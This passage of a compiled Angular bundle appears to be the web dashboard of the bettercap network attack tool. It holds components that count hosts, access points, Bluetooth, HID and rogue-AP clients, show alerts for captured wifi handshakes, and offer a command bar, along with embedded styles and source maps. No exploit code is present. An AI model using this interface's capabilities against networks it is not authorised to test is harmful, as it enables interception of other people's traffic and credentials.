5hdmJhci1uYXYgLnNob3cgPiAubmF2LWxpbmsge1xuICB0ZXh0LXNoYWRvdzogMCAycHggNXB4IHJnYmEoMCwgMCwgMCwgMC4yNiksIDAgMnB4IDVweCByZ2JhKDAsIDAsIDAsIDAuMzMpO1xufVxuXG5saS5yZXBsYXlEYXRlIHtcbiAgcGFkZGluZy10b3A6IDQwcHg7XG4gIGZvbnQtc2l6ZTogMC44cmVtO1xufSIsIkBpbXBvcnQgXCJ2YXJpYWJsZXNcIjtcbkBpbXBvcnQgXCJidXR0b25zXCI7XG5cbi5uYXZiYXIge1xuICAgIHBhZGRpbmc6IC4ycmVtIDA7XG5cbiAgICBAbWVkaWEgKG1pbi13aWR0aDogNzY4cHgpIHtcbiAgICAgICAgcGFkZGluZzogLjVyZW0gMDtcbiAgICB9XG5cbiAgICAubmF2YmFyLW5hdiB7XG4gICAgICAgIGRpc3BsYXk6IGJsb2NrO1xuICAgICAgICB3aWR0aDogMTAwJTtcblxuICAgICAgICBsaS5uYXYtaXRlbSB7XG4gICAgICAgICAgICBmbG9hdDogbGVmdDtcbiAgICAgICAgICAgIG1hcmdpbi1sZWZ0OiA1cHg7XG4gICAgICAgICAgICBcbiAgICAgICAgICAgIEBtZWRpYSAobWluLXdpZHRoOiA3NjhweCkge1xuICAgICAgICAgICAgICAgIG1hcmdpbi1sZWZ0OiAxMHB4O1xuICAgICAgICAgICAgfVxuXG4gICAgICAgICAgICAmOmZpcnN0IHtcbiAgICAgICAgICAgICAgICBtYXJnaW4tbGVmdDogMHB4O1xuICAgICAgICAgICAgfVxuICAgICAgICB9XG4gICAgICAgIFxuICAgICAgICBsaS5yaWdodCB7XG4gICAgICAgICAgICBmbG9hdDogcmlnaHQ7XG4gICAgICAgICAgICBtYXJnaW4tbGVmdDogMDtcbiAgICAgICAgICAgIG1hcmdpbi1yaWdodDogMTBweDtcbiAgICAgICAgfVxuICAgIH1cblxuICAgIC5uYXZiYXItbmF2IC5uYXYtbGluayB7XG4gICAgICAgIHRleHQtYWxpZ246IGNlbnRlcjtcbiAgICAgICAgZGlzcGxheTogdGFibGUtY2VsbDtcbiAgICAgICAgdmVydGljYWwtYWxpZ246IG1pZGRsZTtcbiAgICAgICAgcGFkZGluZy10b3A6IDA7XG4gICAgICAgIHBhZGRpbmctYm90dG9tOiAwO1xuICAgICAgICBoZWlnaHQ6IDUwcHg7XG5cbiAgICAgICAgQG1lZGlhIChtaW4td2lkdGg6IDc2OHB4KSB7XG4gICAgICAgICAgICBoZWlnaHQ6IDcwcHg7XG4gICAgICAgIH1cblxuICAgICAgICAubmF2LXRleHQge1xuICAgICAgICAgICAgZGlzcGxheTogbm9uZTtcbiAgICAgICAgICAgIEBtZWRpYSAobWluLXdpZHRoOiA3NjhweCkge1xuICAgICAgICAgICAgICAgIGRpc3BsYXk6IGlubGluZTtcbiAgICAgICAgICAgIH1cbiAgICAgICAgfVxuXG4gICAgICAgICYgPiAqW2NsYXNzXj0nZmEnXSB7XG4gICAgICAgICAgICBkaXNwbGF5OiBibG9jaztcbiAgICAgICAgICAgIHBvc2l0aW9uOiByZWxhdGl2ZTtcbiAgICAgICAgICAgIHdpZHRoOiA0OHB4O1xuICAgICAgICAgICAgZm9udC1zaXplOiAyNHB4O1xuICAgICAgICAgICAgdG9wOiAwO1xuICAgICAgICAgICAgbWFyZ2luOiAycHggYXV0byA0cHggYXV0bztcbiAgICAgICAgICAgIGxpbmUtaGVpZ2h0OiAyNHB4O1xuXG4gICAgICAgICAgICAuYmFkZ2Uge1xuICAgICAgICAgICAgICAgIGZvbnQtc2l6ZTogMC43NXJlbTtcbiAgICAgICAgICAgICAgICBwb3NpdGlvbjogYWJzb2x1dGU7XG4gICAgICAgICAgICAgICAgcmlnaHQ6IDA7XG4gICAgICAgICAgICAgICAgdG9wOiAtN3B4O1xuICAgICAgICAgICAgICAgIGZvbnQtZmFtaWx5OiBzYW5zLXNlcmlmO1xuICAgICAgICAgICAgfVxuICAgICAgICB9XG4gICAgfVxuXG59XG5cbiNzZXNzaW9uRXJyb3Ige1xuICAgIHBhZGRpbmc6IDVweDtcbiAgICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzQzYTQwO1xufVxuXG5kaXYuZXJyb3ItaGVhZGVyIHtcbiAgICBiYWNrZ3JvdW5kLWNvbG9yOiAjZDIzMjJkO1xuICAgIGNvbG9yOiB3aGl0ZTtcbiAgICBib3JkZXItYm90dG9tOiAxcHggc29saWQgI2MyMjIxZDtcbn1cblxuZGl2LmVycm9yLXRpdGxlIHtcblxufVxuXG5kaXYuZXJyb3ItYm9keSB7XG4gICAgdGV4dC1hbGlnbjogY2VudGVyO1xufVxuXG4vLyBodHRwczovL3N0YWNrb3ZlcmZsb3cuY29tL3F1ZXN0aW9ucy81Mzk4OTQ0NS9uZ3gtdG9hc3RyLXRvYXN0LW5vdC1zaG93aW5nLWluLWFuZ3VsYXItN1xuLnRvYXN0LWJvb3RzdHJhcC1jb21wYXRpYmlsaXR5LWZpeCB7XG4gIG9wYWNpdHk6MTtcbn1cblxuZGl2LnRvYXN0LW1lc3NhZ2Uge1xuICAgIGZvbnQtc2l6ZTogMTByZW0gIWltcG9ydGFudDtcbn1cblxuLnBpbm5lZDphZnRlciB7XG4gICAgLy8gZm9udC1mYW1pbHk6ICdGb250IEF3ZXNvbWUgNSBGcmVlJztcbiAgICAvLyBmb250LXdlaWdodDogOTAwO1xuICAgIC8vIGNvbnRlbnQ6ICdcXGYwOGQnO1xufVxuXG4vLyBvdmVycmlkZSB0ZXh0LW11dGVkXG4ubmF2YmFyLWRhcmsgLm5hdmJhci1uYXYgLmFjdGl2ZT4ubmF2LWxpbmssIC5uYXZiYXItZGFyayAubmF2YmFyLW5hdiAubmF2LWxpbmsuYWN0aXZlLCAubmF2YmFyLWRhcmsgLm5hdmJhci1uYXYgLm5hdi1saW5rLnNob3csIC5uYXZiYXItZGFyayAubmF2YmFyLW5hdiAuc2hvdz4ubmF2LWxpbmsge1xuICAgIHRleHQtc2hhZG93OiAwIDJweCA1cHggcmdiYSgwLDAsMCwwLjI2KSwgMCAycHggNXB4IHJnYmEoMCwwLDAsMC4zMyk7XG59XG5cbmxpLnJlcGxheURhdGUge1xuICAgIHBhZGRpbmctdG9wOiA0MHB4OyBcbiAgICBmb250LXNpemU6IC44cmVtO1xufVxuIl19 */"

/***/ }),

/***/ "./src/app/components/main-header/main-header.component.ts":
/*!*****************************************************************!*\
  !*** ./src/app/components/main-header/main-header.component.ts ***!
  \*****************************************************************/
/*! exports provided: MainHeaderComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "MainHeaderComponent", function() { return MainHeaderComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _angular_router__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! @angular/router */ "./node_modules/@angular/router/fesm5/router.js");
/* harmony import */ var ngx_toastr__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ngx-toastr */ "./node_modules/ngx-toastr/fesm5/ngx-toastr.js");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _event_event_component__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../event/event.component */ "./src/app/components/event/event.component.ts");






var MainHeaderComponent = /** @class */ (function () {
    function MainHeaderComponent(api, router, toastr, resolver, injector) {
        this.api = api;
        this.router = router;
        this.toastr = toastr;
        this.resolver = resolver;
        this.injector = injector;
        this.apiFirstUpdate = true;
        this.rest = null;
        this.counters = {
            events: 0,
            hosts: 0,
            aps: 0,
            ble: 0,
            hid: 0,
            gps: 0,
            can: 0,
            caplets: 0,
            rogue: 0,
            running: 0
        };
        this.subscriptions = [];
        this.modNotificationCache = {};
        this.updateSession(this.api.session);
        this.updateEvents(this.api.events, true);
    }
    MainHeaderComponent.prototype.skipError = function (error) {
        return false;
    };
    MainHeaderComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.subscriptions = [
            this.api.onNewData.subscribe(function (session) {
                _this.updateSession(session);
            }),
            this.api.onNewEvents.subscribe(function (events) {
                _this.updateEvents(events, _this.apiFirstUpdate);
                _this.apiFirstUpdate = false;
            }),
            this.api.onSessionError.subscribe(function (error) {
                console.error("session error", error);
                _this.apiFirstUpdate = true;
                _this.sessionError = error;
            }),
            this.api.onCommandError.subscribe(function (error) {
                console.error("command error", error);
                _this.commandError = error;
                $('#commandError').modal('show');
            })
        ];
    };
    MainHeaderComponent.prototype.ngOnDestroy = function () {
        for (var i = 0; i < this.subscriptions.length; i++) {
            this.subscriptions[i].unsubscribe();
        }
        this.subscriptions = [];
    };
    MainHeaderComponent.prototype.updateSession = function (session) {
        this.rest = this.api.module('api.rest');
        this.sessionError = null;
        this.counters.hosts = session.lan['hosts'].length || 0;
        this.counters.aps = session.wifi['aps'].length || 0;
        var wifiMod = session.modules.find(function (m) { return m.name == 'wifi'; });
        var rogue = wifiMod && wifiMod.state && wifiMod.state.rogue ? wifiMod.state.rogue : null;
        this.counters.rogue = rogue && rogue.running && rogue.clients ? rogue.clients.length : 0;
        this.counters.ble = session.ble['devices'].length || 0;
        this.counters.hid = session.hid['devices'].length || 0;
        this.counters.can = session.can['devices'].length || 0;
        this.counters.gps = this.api.module('gps').running ? (session.gps.NumSatellites || 0) : 0;
        this.counters.caplets = session.caplets.length || 0;
        this.counters.running = session.modules.filter(function (m) { return m.running; }).length;
    };
    MainHeaderComponent.prototype.eventCacheKey = function (event) {
        var key = event.tag + "::";
        if (typeof event.data == 'string')
            key += event.data + "::";
        else
            key += "{}::";
        key += event.time;
        return key;
    };
    MainHeaderComponent.prototype.eventHTML = function (event) {
        // reuse the EventComponent at runtime to get the same HTML
        // we'd have in the event table ... reusability FTW ^_^
        var factory = this.resolver.resolveComponentFactory(_event_event_component__WEBPACK_IMPORTED_MODULE_5__["EventComponent"]);
        var component = factory.create(this.injector);
        component.instance.event = event;
        component.changeDetectorRef.detectChanges();
        return component.location.nativeElement.innerHTML;
    };
    MainHeaderComponent.prototype.isTrackedEvent = function (event) {
        // modules start and stop events
        if (event.tag.indexOf('mod.') == 0)
            return true;
        // generic logs (but not the syn.scan progress or hid payloads)
        if (event.tag == 'sys.log' && event.data.Message.indexOf('syn.scan') == -1 && event.data.Message.indexOf('payload for') == -1)
            return true;
        // some recon module got a new target
        // if( event.tag.indexOf('.new') != -1 && event.tag != 'wifi.client.new' )
        // return true;
        // wifi l00t
        if (event.tag == 'wifi.client.handshake')
            return true;
        return false;
    };
    MainHeaderComponent.prototype.eventClass = function (event) {
        if (event.tag == 'mod.started' || event.tag.indexOf('.new') != -1)
            return 'toast-success';
        else if (event.tag == 'mod.stopped' || event.tag == 'wifi.client.handshake')
            return 'toast-warning';
        else if (event.tag == 'sys.log') {
            if (event.data.Level == 3 /* WARNING */)
                return 'toast-warning';
            else if (event.data.Level == 4 /* ERROR */ || event.data.Level == 5 /* FATAL */)
                return 'toast-error';
        }
        return 'toast-info';
    };
    MainHeaderComponent.prototype.handleTrackedEvent = function (event, firstUpdate) {
        // since we're constantly polling for /api/events and we'll
        // end up getting the same events we already shown in multiple
        // requests, we need to "cache" this information to avoid showing
        // the same notification more than once.
        var evKey = this.eventCacheKey(event);
        if (evKey in this.modNotificationCache === false) {
            this.modNotificationCache[evKey] = true;
            // first time we get the event we don't want to notify the user,
            // otherwise dozens of notifications might be generated after
            // a page refresh
            if (firstUpdate == false && !this.api.module('api.rest').state.replaying) {
                this.toastr.show(this.eventHTML(event), event.tag, {
                    // any dangerous stuff should already be escaped by the 
                    // EventComponent anyway ... i hope ... ... i hope ...
                    enableHtml: true,
                    toastClass: 'ngx-toastr ' + this.eventClass(event)
                });
            }
        }
    };
    MainHeaderComponent.prototype.updateEvents = function (events, firstUpdate) {
        if (firstUpdate === void 0) { firstUpdate = false; }
        this.sessionError = null;
        this.counters.events = events.length;
        if (this.counters.events == 0) {
            this.toastr.clear();
        }
        else {
            for (var i = 0; i < this.counters.events; i++) {
                var event_1 = events[i];
                if (this.isTrackedEvent(event_1)) {
                    this.handleTrackedEvent(event_1, firstUpdate);
                }
            }
        }
    };
    MainHeaderComponent.prototype.logout = function () {
        this.api.logout();
        this.router.navigateByUrl("/login");
    };
    MainHeaderComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-main-header',
            template: __webpack_require__(/*! ./main-header.component.html */ "./src/app/components/main-header/main-header.component.html"),
            styles: [__webpack_require__(/*! ./main-header.component.scss */ "./src/app/components/main-header/main-header.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_4__["ApiService"],
            _angular_router__WEBPACK_IMPORTED_MODULE_2__["Router"],
            ngx_toastr__WEBPACK_IMPORTED_MODULE_3__["ToastrService"],
            _angular_core__WEBPACK_IMPORTED_MODULE_1__["ComponentFactoryResolver"],
            _angular_core__WEBPACK_IMPORTED_MODULE_1__["Injector"]])
    ], MainHeaderComponent);
    return MainHeaderComponent;
}());



/***/ }),

/***/ "./src/app/components/modicon.pipe.ts":
/*!********************************************!*\
  !*** ./src/app/components/modicon.pipe.ts ***!
  \********************************************/
/*! exports provided: ModIconPipe */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "ModIconPipe", function() { return ModIconPipe; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var ModIconPipe = /** @class */ (function () {
    function ModIconPipe() {
    }
    ModIconPipe.prototype.transform = function (name) {
        if (name == 'caplets')
            return 'scroll';
        else if (name == 'hid')
            return 'keyboard';
        else if (name == 'wifi')
            return 'wifi';
        else if (name == 'gps')
            return 'globe';
        else if (name == 'update')
            return 'download';
        else if (name.indexOf('proxy') != -1)
            return 'filter';
        else if (name.indexOf('server') != -1)
            return 'server';
        else if (name.indexOf('recon') != -1)
            return 'eye';
        else if (name.indexOf('spoof') != -1)
            return 'radiation';
        else if (name.indexOf('net.') === 0)
            return 'network-wired';
        return 'tools';
    };
    ModIconPipe = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Pipe"])({ name: 'modicon' })
    ], ModIconPipe);
    return ModIconPipe;
}());



/***/ }),

/***/ "./src/app/components/omnibar/omnibar.component.html":
/*!***********************************************************!*\
  !*** ./src/app/components/omnibar/omnibar.component.html ***!
  \***********************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"omnibar collapse\" [class.show]=\"api.settings.omnibar\" id=\"omniCollapse\">\n\n  <div *ngIf=\"withCmd\" class=\"row\">\n\n    <div *ngIf=\"rest.state.replaying\" class=\"col-md-12\">\n      <div class=\"input-group input-group-sm\">\n        \n        <button \n            *ngIf=\"rest.state.replaying\"\n             type=\"button\" \n             class=\"btn btn-dark btn-sm\" \n             placement=\"right\" \n             ngbTooltip=\"{{ api.isPaused() ? 'Continue' : 'Pause' }} replay.\"\n             (click)=\"api.paused = !api.paused\">\n          <i *ngIf=\"api.isPaused()\" class=\"fas fa-play\"></i>\n          <i *ngIf=\"!api.isPaused()\" class=\"fas fa-pause\"></i>\n        </button>\n\n        <button \n           type=\"button\" \n           class=\"btn btn-dark btn-sm\" \n           placement=\"right\" \n           ngbTooltip=\"Stop replay.\"\n           (click)=\"stopReplaying()\">\n          <i class=\"fas fa-stop\"></i>\n        </button>\n\n        <button class=\"btn btn-dark btn-sm\" ngbTooltip=\"Replaying {{ api.session.polled_at | date:'short' }}\">\n          {{ curReplaytime() | rectime }}\n        </button>\n\n        <input \n         type=\"range\" \n         id=\"replayRange\"\n         class=\"custom-range\" \n         (change)=\"setReplayFrame($event.target.value)\" \n         min=\"0\" \n         max=\"{{ rest.state.rec_frames }}\" \n         value=\"{{ rest.state.rec_cur_frame }}\">\n\n        <button class=\"btn btn-dark btn-sm\">\n          {{ rest.state.rec_time | rectime }}\n        </button>\n\n      </div>\n    </div>\n\n    <div class=\"col-md-12\" *ngIf=\"!rest.state.replaying\">\n      <div class=\"input-group input-group-sm\">\n\n        <button \n           *ngIf=\"rest.state.recording\"\n           type=\"button\" \n           class=\"btn btn-dark btn-sm\" \n           ngbTooltip=\"Stop recording the session.\" \n           placement=\"right\" \n           (click)=\"stopRecording()\">\n          <i class=\"fas fa-stop\"></i>\n          {{ rest.state.rec_time | rectime }}\n        </button>\n\n        <button *ngIf=\"rest.state.loading\" class=\"btn btn-sm btn-dark\" disabled>\n          loading ...\n        </button>\n\n        <div ngbDropdown *ngIf=\"withLimit && !rest.state.recording && !rest.state.replaying && !rest.state.loading\">\n          <button ngbDropdownToggle \n           ngbTooltip=\"Record or replay the session.\"\n           placement=\"right\"\n           class=\"btn btn-dark btn-sm\">\n            <i class=\"fas fa-video\"></i>\n          </button>\n\n          <div ngbDropdownMenu class=\"menu-dropdown\">\n            <ul>\n              <li>\n                <a (click)=\"showRecordModal()\">\n                  <i class=\"fas fa-circle\" style=\"color: darkred\"></i> Record Session\n                </a>\n              </li>\n              <li>\n                <a (click)=\"showReplayModal()\">\n                  <i class=\"fas fa-folder-open\"></i> Replay\n                </a>\n              </li>\n            </ul>\n          </div>\n        </div>\n\n        <button \n           type=\"button\" \n           class=\"btn btn-dark btn-sm\" \n           ngbTooltip=\"{{ api.isPaused() ? 'Resume API polling.' : 'Pause API polling and freeze the UI for editing.' }}\" \n           placement=\"right\" \n           (click)=\"api.paused = !api.paused\">\n          <i *ngIf=\"api.isPaused()\" class=\"fas fa-play\"></i>\n          <span *ngIf=\"!api.isPaused()\">\n            {{ api.ping }}ms\n          </span>\n        </button>\n\n        <button \n           *ngIf=\"clearCmd\" \n           type=\"button\" \n           class=\"btn btn-dark btn-sm\" \n           ngbTooltip=\"Clear records from the current view.\" \n           placement=\"right\" \n           (click)=\"onClearClicked()\">\n          <i class=\"fas fa-trash-alt\"></i>\n        </button>\n\n        <ng-container *ngIf=\"withLimit\">\n          <select \n              (change)=\"api.settings.events = $event.target.value\" \n              placement=\"right\"\n              ngbTooltip=\"Set how many events to display.\">\n            <option value=\"15\" [selected]=\"api.settings.events == 15\">15</option>\n            <option value=\"25\" [selected]=\"api.settings.events == 25\">25</option>\n            <option value=\"50\" [selected]=\"api.settings.events == 50\">50</option>\n            <option value=\"100\" [selected]=\"api.settings.events == 100\">100</option>\n            <option value=\"500\" [selected]=\"api.settings.events == 500\">500</option>\n          </select>\n        </ng-container>\n\n        <ng-container *ngIf=\"withIfaces\">\n          <span \n            *ngIf=\"ifaces.length == 0\" \n            ngbTooltip=\"No compatible interfaces found. Disconnect from any network the wireless interface you want to use for scanning.\"\n            placement=\"right\"\n            class=\"badge badge-warning\" \n            style=\"margin: 3px; padding-top:7px\">\n            <i class=\"fas fa-exclamation-triangle\"></i>\n          </span>\n          <select \n              id=\"wifiiface\"\n              *ngIf=\"ifaces.length > 0\"\n              [disabled]=\"api.module('wifi').running\" \n              (change)=\"onSetWifiInterface($event.target.value)\" \n              ngbTooltip=\"Change the wifi.interface parameter.\">\n            <option \n                *ngFor=\"let iface of ifaces\" \n                value=\"{{ iface.name }}\"\n                [selected]=\"isWifiIface(iface)\"\n                >{{ iface.name }}</option>\n          </select>\n        </ng-container>\n\n        <span *ngFor=\"let mod of modules | keyvalue\">\n          <button \n            type=\"button\" \n            class=\"btn btn-dark btn-sm\" \n            ngbTooltip=\"{{(enabled[mod.key] ? 'Stop ' : 'Start ') + mod.key + ' module.'}}\" \n            placement=\"right\" \n            (click)=\"onModuleToggleClicked(mod)\">\n            <i *ngIf=\"enabled[mod.key]\" class=\"fas fa-stop\"></i>\n            <i *ngIf=\"!enabled[mod.key]\" class=\"fas fa-play\"></i>\n          </button>\n        </span>\n\n        <div class=\"input-group-prepend\">\n          <span class=\"input-group-text\">\n            <i class=\"fas fa-terminal\"></i>\n          </span>\n        </div>\n        <input [ngbTypeahead]=\"searchCommand\" [(ngModel)]=\"cmd\" id=\"cmd\" (keyup.enter)=\"onCmd()\" type=\"text\" class=\"form-control\" placeholder=\"Command bar ...\" aria-label=\"Command bar ...\"/>\n\n        <button \n           type=\"button\" \n           class=\"btn btn-dark btn-sm\" \n           ngbTooltip=\"Hide Omnibar\" \n           placement=\"left\" \n           (click)=\"api.settings.omnibar = false\">\n          <i class=\"far fa-caret-square-up\"></i>\n        </button>\n      </div>\n    </div>\n  </div>\n\n  <div class=\"row\">\n    <div class=\"col-md-12\">\n      <div class=\"input-group input-group-sm\">\n        <input [(ngModel)]=\"svc.query\" type=\"text\" class=\"form-control\" placeholder=\"Search ...\" aria-label=\"Search\"/>\n      </div>\n    </div>\n  </div>\n\n</div>\n\n<div id=\"recordModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"recordModalTitle\">\n  <div class=\"modal-dialog\" role=\"document\">\n    <div class=\"modal-content\">\n      <div class=\"modal-header\">\n        <div class=\"modal-title\">\n          <h5 id=\"recordModalTitle\">Record File</h5>\n        </div>\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\n          <span aria-hidden=\"true\">&times;</span>\n        </button>\n      </div>\n      <div class=\"modal-body\">\n        <form (ngSubmit)=\"doRecord()\">\n          <div class=\"form-group row\">\n            <div class=\"col\">\n              <input type=\"text\" class=\"form-control\" id=\"recordFile\" value=\"\">\n            </div>\n          </div>\n          <div class=\"text-right\">\n            <button type=\"submit\" class=\"btn btn-dark\">Start Recording</button>\n          </div>\n        </form>\n      </div>\n    </div>\n  </div>\n</div>\n\n<div id=\"loadingModal\" class=\"modal fade\" data-backdrop=\"static\" data-keyboard=\"false\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"loadingModalTitle\">\n  <div class=\"modal-dialog\" role=\"document\">\n    <div class=\"modal-content\">\n      <div class=\"modal-body\">\n          Loading session from {{ rest.state.rec_filename.split('/').pop() }} ...\n          <br>\n          <br/>\n          <ngb-progressbar \n            type=\"success\" \n            [value]=\"rest.state.load_progress\"\n            [striped]=\"true\" \n            [animated]=\"true\">\n              <i>{{ rest.state.load_progress | number:'1.0-0' }}%</i>\n          </ngb-progressbar>\n      </div>\n    </div>\n  </div>\n</div>\n\n<div id=\"replayModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"replayModalTitle\">\n  <div class=\"modal-dialog\" role=\"document\">\n    <div class=\"modal-content\">\n      <div class=\"modal-header\">\n        <div class=\"modal-title\">\n          <h5 id=\"replayModalTitle\">Replay Session File</h5>\n        </div>\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\n          <span aria-hidden=\"true\">&times;</span>\n        </button>\n      </div>\n      <div class=\"modal-body\">\n        <form (ngSubmit)=\"doReplay()\">\n          <div class=\"form-group row\">\n            <div class=\"col\">\n              <input type=\"text\" class=\"form-control\" id=\"replayFile\" value=\"\">\n            </div>\n          </div>\n          <div class=\"text-right\">\n            <button type=\"submit\" class=\"btn btn-dark\">Replay</button>\n          </div>\n        </form>\n      </div>\n    </div>\n  </div>\n</div>\n\n"

/***/ }),

/***/ "./src/app/components/omnibar/omnibar.component.scss":
/*!***********************************************************!*\
  !*** ./src/app/components/omnibar/omnibar.component.scss ***!
  \***********************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = ".omnibar {\n  padding: 5px;\n  padding-top: 0;\n  background-color: #343a40;\n  padding-bottom: 10px;\n}\n.omnibar button {\n  background-color: #333;\n  color: #999;\n}\n.omnibar input,\n.omnibar select,\n.omnibar label {\n  background-color: #333;\n  border: 1px solid #353535;\n  color: #aaa;\n}\n.omnibar select {\n  font-size: 0.8rem;\n}\n.omnibar .input-group-text {\n  border: 1px solid #353535;\n  background-color: #333;\n  color: #999;\n}\n.input-group > .custom-range {\n  display: block;\n  height: calc(2.25rem + 2px);\n  padding: 0 0.75rem;\n  font-size: 1rem;\n  line-height: 1.5;\n  background-clip: padding-box;\n  border-radius: 0.25rem;\n  transition: box-shadow 0.15s ease-in-out;\n}\n.input-group > .custom-range {\n  position: relative;\n  flex: 1 1 auto;\n  width: 1%;\n  margin-bottom: 0;\n}\n.input-group > .custom-range:focus {\n  z-index: 3;\n}\n.input-group-sm > .custom-range {\n  height: calc(1.8125rem + 2px);\n  padding: 0 0.5rem;\n  font-size: 0.875rem;\n  line-height: 1.5;\n  border-radius: 0.2rem;\n}\n.input-group-lg > .custom-range {\n  height: calc(2.875rem + 2px);\n  padding-left: 0 1rem;\n  font-size: 1.25rem;\n  line-height: 1.5;\n  border-radius: 0.3rem;\n}\n.input-group > .custom-range:not(:last-child) {\n  border-top-right-radius: 0;\n  border-bottom-right-radius: 0;\n}\n.input-group > .custom-range:not(:first-child) {\n  border-top-left-radius: 0;\n  border-bottom-left-radius: 0;\n}\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi9ob21lL2V2aWxzb2NrZXQvTGFiL2JldHRlcmNhcC91aS9zcmMvYXBwL2NvbXBvbmVudHMvb21uaWJhci9vbW5pYmFyLmNvbXBvbmVudC5zY3NzIiwic3JjL2FwcC9jb21wb25lbnRzL29tbmliYXIvb21uaWJhci5jb21wb25lbnQuc2NzcyJdLCJuYW1lcyI6W10sIm1hcHBpbmdzIjoiQUFBQTtFQUNJLFlBQUE7RUFDQSxjQUFBO0VBQ0EseUJBQUE7RUFFQSxvQkFBQTtBQ0FKO0FERUk7RUFDSSxzQkFBQTtFQUNBLFdBQUE7QUNBUjtBREdJOzs7RUFHSSxzQkFBQTtFQUNBLHlCQUFBO0VBQ0EsV0FBQTtBQ0RSO0FEUUk7RUFDSSxpQkFBQTtBQ05SO0FEU0k7RUFDSSx5QkFBQTtFQUNBLHNCQUFBO0VBQ0EsV0FBQTtBQ1BSO0FEWUE7RUFDRSxjQUFBO0VBQ0EsMkJBQUE7RUFDQSxrQkFBQTtFQUNBLGVBQUE7RUFDQSxnQkFBQTtFQUNBLDRCQUFBO0VBQ0Esc0JBQUE7RUFDQSx3Q0FBQTtBQ1RGO0FEV0E7RUFDRSxrQkFBQTtFQUVBLGNBQUE7RUFDQSxTQUFBO0VBQ0EsZ0JBQUE7QUNSRjtBRFVBO0VBQ0UsVUFBQTtBQ1BGO0FEU0E7RUFDRSw2QkFBQTtFQUNBLGlCQUFBO0VBQ0EsbUJBQUE7RUFDQSxnQkFBQTtFQUNBLHFCQUFBO0FDTkY7QURRQTtFQUNFLDRCQUFBO0VBQ0Esb0JBQUE7RUFDQSxrQkFBQTtFQUNBLGdCQUFBO0VBQ0EscUJBQUE7QUNMRjtBRE9BO0VBQ0UsMEJBQUE7RUFDQSw2QkFBQTtBQ0pGO0FETUE7RUFDRSx5QkFBQTtFQUNBLDRCQUFBO0FDSEYiLCJmaWxlIjoic3JjL2FwcC9jb21wb25lbnRzL29tbmliYXIvb21uaWJhci5jb21wb25lbnQuc2NzcyIsInNvdXJjZXNDb250ZW50IjpbIi5vbW5pYmFyIHtcbiAgICBwYWRkaW5nOiA1cHg7XG4gICAgcGFkZGluZy10b3A6IDA7XG4gICAgYmFja2dyb3VuZC1jb2xvcjogIzM0M2E0MDtcbiAgICAvLyBib3JkZXItYm90dG9tOiAxcHggc29saWQgIzIyMjtcbiAgICBwYWRkaW5nLWJvdHRvbTogMTBweDtcblxuICAgIGJ1dHRvbiB7XG4gICAgICAgIGJhY2tncm91bmQtY29sb3I6IzMzMzsgXG4gICAgICAgIGNvbG9yOiAjOTk5O1xuICAgIH1cblxuICAgIGlucHV0LFxuICAgIHNlbGVjdCxcbiAgICBsYWJlbCB7XG4gICAgICAgIGJhY2tncm91bmQtY29sb3I6IzMzMzsgXG4gICAgICAgIGJvcmRlcjogMXB4IHNvbGlkICMzNTM1MzU7IFxuICAgICAgICBjb2xvcjogI2FhYTtcbiAgICB9XG5cbiAgICBsYWJlbCB7XG5cbiAgICB9XG5cbiAgICBzZWxlY3Qge1xuICAgICAgICBmb250LXNpemU6IC44cmVtO1xuICAgIH1cblxuICAgIC5pbnB1dC1ncm91cC10ZXh0IHtcbiAgICAgICAgYm9yZGVyOiAxcHggc29saWQgIzM1MzUzNTsgXG4gICAgICAgIGJhY2tncm91bmQtY29sb3I6IzMzMzsgXG4gICAgICAgIGNvbG9yOiAjOTk5O1xuICAgIH1cbn1cblxuLy8gaHR0cHM6Ly9naXRodWIuY29tL3R3YnMvYm9vdHN0cmFwL2lzc3Vlcy8yNzU3MlxuLmlucHV0LWdyb3VwID4gLmN1c3RvbS1yYW5nZSB7XG4gIGRpc3BsYXk6IGJsb2NrO1xuICBoZWlnaHQ6IGNhbGMoMi4yNXJlbSArIDJweCk7XG4gIHBhZGRpbmc6IDAgLjc1cmVtO1xuICBmb250LXNpemU6IDFyZW07XG4gIGxpbmUtaGVpZ2h0OiAxLjU7XG4gI